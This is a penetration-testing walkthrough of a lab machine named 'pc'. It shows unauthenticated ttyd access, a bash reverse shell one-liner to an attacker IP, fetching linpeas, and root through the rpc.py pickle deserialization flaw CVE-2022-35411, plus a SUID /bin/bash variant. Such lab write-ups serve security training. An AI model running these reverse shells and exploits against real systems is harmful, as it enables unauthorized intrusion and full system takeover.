# pc

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.139.26
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0))
- **8000** — HTTP (ttyd 1.7.3-a2312cb (libwebsockets 3.2.0))
- **65432** — HTTP (Uvicorn)

Browsed to `http://192.168.139.210:8000` — identified as a browser-based terminal running `ttyd`, providing a shell as `user@pc` without any authentication.

Upgraded the terminal by spawning a reverse shell and catching it with `penelope`:

```
user@pc:/home/user$ bash -i >& /dev/tcp/192.168.45.208/4444 0>&1

# penelope
user@pc:/home/user$ whoami
user
```

There is no `local.txt` flag on this machine.

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
user@pc:/home/user$ cd /tmp
user@pc:/tmp$ which wget
/usr/bin/wget

user@pc:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh` to enumerate privilege escalation vectors:

```
user@pc:/tmp$ chmod +x linpeas.sh
user@pc:/tmp$ ./linpeas.sh
```

Important findings from the output:

```
══════════╣ Running processes (cleaned) (T1057)
root           1  0.3  0.6 103960 13008 ?        Ss   12:45   0:05 /sbin/init maybe-ubiquity
root         488  0.0  1.1  68588 22388 ?        S<s  12:45   0:00 /lib/systemd/systemd-journald
root         522  0.0  0.3  22760  6280 ?        Ss   12:45   0:00 /lib/systemd/systemd-udevd
root         690  0.0  0.8 345708 17948 ?        SLsl 12:45   0:00 /sbin/multipathd -d -s
systemd+     736  0.0  0.3 164616  6092 ?        Ssl  12:45   0:00 /lib/systemd/systemd-timesyncd
  └─(Caps) 0x0000000002000000=cap_sys_time
root         748  0.0  0.5  47544 10508 ?        Ss   12:45   0:00 /usr/bin/VGAuthService
root         749  0.0  0.4 237812  8460 ?        Ssl  12:45   0:00 /usr/bin/vmtoolsd
systemd+     828  0.0  0.3  19176  7840 ?        Ss   12:45   0:00 /lib/systemd/systemd-networkd
  └─(Caps) 0x0000000000003c00=cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw
systemd+     830  0.0  0.6  24684 12144 ?        Ss   12:45   0:00 /lib/systemd/systemd-resolved
root         841  0.1  0.3 235568  7264 ?        Ssl  12:45   0:02 /usr/lib/accountsservice/accounts-daemon
root         844  0.0  0.1   6816  2788 ?        Ss   12:45   0:00 /usr/sbin/cron -f
message+     845  0.0  0.2   7672  4912 ?        Ss   12:45   0:00 /usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
  └─(Caps) 0x0000000020000000=cap_audit_write
root         850  0.0  0.1  81960  3684 ?        Ssl  12:45   0:00 /usr/sbin/irqbalance --foreground
root         851  0.0  0.9  29668 18560 ?        Ss   12:45   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root         852  0.0  0.3 232728  6760 ?        Ssl  12:45   0:00 /usr/lib/policykit-1/polkitd --no-debug
syslog       855  0.0  0.2 224492  5404 ?        Ssl  12:45   0:00 /usr/sbin/rsyslogd -n -iNONE
root         860  0.0  1.4 1319428 28512 ?       Ssl  12:45   0:00 /usr/lib/snapd/snapd
root         862  3.4  1.1  31288 24148 ?        Ss   12:45   1:04 /usr/bin/python3 /usr/bin/supervisord -n -c /etc/supervisor/supervisord.conf
root        1054 15.1  7.2 153308 145592 ?       S    12:45   4:41  _ python3 /opt/rpc.py
...
```

The output revealed that `root` is running a Python script at `/opt/rpc.py`. Examined the script:

```
user@pc:/tmp$ cat /opt/rpc.py
from typing import AsyncGenerator
from typing_extensions import TypedDict

import uvicorn
from rpcpy import RPC

app = RPC(mode="ASGI")


@app.register
async def none() -> None:
    return


@app.register
async def sayhi(name: str) -> str:
    return f"hi {name}"


@app.register
async def yield_data(max_num: int) -> AsyncGenerator[int, None]:
    for i in range(max_num):
        yield i


D = TypedDict("D", {"key": str, "other-key": str})


@app.register
async def query_dict(value: str) -> D:
    return {"key": value, "other-key": value}


if __name__ == "__main__":
    uvicorn.run(app, interface="asgi3", host="0.0.0.0", port=65432)
```

The script itself did not reveal anything immediately exploitable. Checked the version of the `rpc.py` package installed on the system:

```
user@pc:/home/user$ pip show rpc.py
Name: rpc.py
Version: 0.6.0
Summary: An fast and powerful RPC framework based on ASGI/WSGI.
Home-page: https://github.com/abersheeran/rpc.py
Author: abersheeran
Author-email: me@abersheeran.com
License: Apache-2.0
Location: /usr/local/lib/python3.8/dist-packages
Requires: baize
Required-by:
```

Searched online for `rpc.py` version 0.6.0 vulnerabilities — found that it is affected by **CVE-2022-35411**, a critical remote code execution vulnerability caused by insecure pickle deserialization. An unauthenticated client can trigger arbitrary code execution by sending a `serializer: pickle` HTTP header. A proof-of-concept exploit script was located at [CSpanias/rpc-rce.py](https://github.com/CSpanias/rpc-rce.py).

Ran the CVE-2022-35411 exploit script and caught a reverse shell using `penelope`:

```
python3 rpc-rce.py --lhost 192.168.45.208 --lport 4444 --target http://192.168.139.210:65432/sayhi
[INFO] Target RPC.py instance: http://192.168.139.210:65432/sayhi
[INFO] Sending test payload (curl)
[INFO] Sending reverse shell payload

# penelope
root@pc:/# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@pc:/# cd /root
root@pc:/root# cat proof.txt
dd1752cce9ef413be4d9d0f527814cff
```

### Alternative Privilege Escalation — SUID /bin/bash

Exploit CVE-2022-35411 to set the SUID bit on `/bin/bash` instead of spawning a direct reverse shell. After gaining access to the target via the ttyd terminal on port 8000, craft a pickle deserialization payload that executes `chmod u+s /bin/bash`. This sets the SUID bit on the bash binary. Then spawn a root shell by running `/bin/bash -p` as the unprivileged user:

```
/bin/bash -p -i
bash-5.0# id
uid=1000(user) gid=1000(user) euid=0(root) groups=1000(user)
```

Credit: [The Husky Hacker — PC Writeup](https://hackindex.io/writeups/pc)
